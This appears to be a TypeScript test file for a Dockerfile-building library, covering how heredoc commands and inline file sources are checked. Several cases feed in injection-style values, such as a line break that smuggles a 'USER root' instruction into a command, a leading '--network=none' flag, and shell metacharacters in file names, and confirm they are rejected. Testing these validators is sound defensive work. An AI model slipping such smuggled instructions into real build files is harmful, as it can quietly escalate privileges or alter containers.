  });
});

describe("shellWithHeredocs()", () => {
  const fields = (result: Result<unknown, Array<ValidationError>>) =>
    result.match(
      () => [],
      (errors) => errors.map((e) => e.field),
    );

  it("pairs each body with the heredoc that starts it", () => {
    expect(shellWithHeredocs("cat <<A && cat <<-'B'", [["1"], []])._unsafeUnwrap()).toEqual({
      command: "cat <<A && cat <<-'B'",
      heredocs: [
        { delimiter: "A", lines: ["1"] },
        { delimiter: "B", lines: [] },
      ],
    });
  });

  it.each<[string, string, [Array<string>, ...Array<Array<string>>], string]>([
    ["no heredoc", "cat <<< x", [["1"]], "bodies"],
    ["a quoted <<", "echo '<<A'", [["1"]], "bodies"],
    ["too few bodies", "cat <<A <<B", [["1"]], "bodies"],
    ["a line that ends the heredoc", "cat <<A", [["1", "A"]], "bodies[0][1]"],
    ["a tabbed line that ends the heredoc", "cat <<-A", [["\tA"]], "bodies[0][0]"],
    ["a line break in a body", "cat <<A", [["1\n2"]], "bodies[0][0]"],
    ["a line break in the command", "cat <<A\nUSER root", [["1"]], "command"],
    ["a trailing backslash", "cat <<A \\", [["1"]], "command"],
    ["a leading --", "--network=none cat <<A", [["1"]], "command"],
  ])("rejects %s", (_name, command, bodies, field) => {
    expect(fields(shellWithHeredocs(command, bodies))).toEqual([field]);
  });

  it("allows a tab before the name in a heredoc that doesn't strip tabs", () => {
    expect(shellWithHeredocs("cat <<A", [["\tA"]]).isOk()).toBe(true);
  });
});

describe("inlineFile()", () => {
  it("is a source for copy() and add()", () => {
    const file = inlineFile("app.conf", ["port=80"]);

    expect(copy([file, "x"], "/etc/")._unsafeUnwrap().src).toEqual([
      { name: "app.conf", lines: ["port=80"], expand: false },
      "x",
    ]);
    expect(add(file, "/etc/")._unsafeUnwrap().src).toHaveLength(1);
  });

  it.each(["", "a b", "'a'", "a\\b", "$a", "<a", "-a", "a\nb"])("rejects the name %j", (name) => {
    expect(inlineFile(name, []).isErr()).toBe(true);
  });

  it("rejects a line that ends the file", () => {
    expect(inlineFile("a", ["1", "a"])._unsafeUnwrapErr()).toMatchObject([{ field: "lines[1]" }]);
  });

  it.each<[string, () => Result<unknown, Array<ValidationError>>, string]>([
    ["a bad inline file", () => copy(["x", inlineFile("a b", [])], "/d"), "src[1].name"],
    ["a path that is a heredoc", () => copy("<<EOF", "/d"), "src[0]"],
    ["a destination that is a heredoc", () => add("a", "<<EOF"), "dest"],
    [
      "two files with one name",
      () => copy([inlineFile("a", []), inlineFile("a", [])], "/d"),
      "src",
    ],
    [
      "an inline file and a path that contains a space",
      () => copy([inlineFile("a", []), "b c"], "/d"),
      "src",
    ],
    [
      "an inline file and a path with an unmatched quote",
      () => copy([inlineFile("a", []), "b'"], "/d"),
      "src",
    ],
  ])("copy() and add() reject %s", (_name, make, field) => {
    expect(make()._unsafeUnwrapErr()).toMatchObject([{ field }]);
  });
});
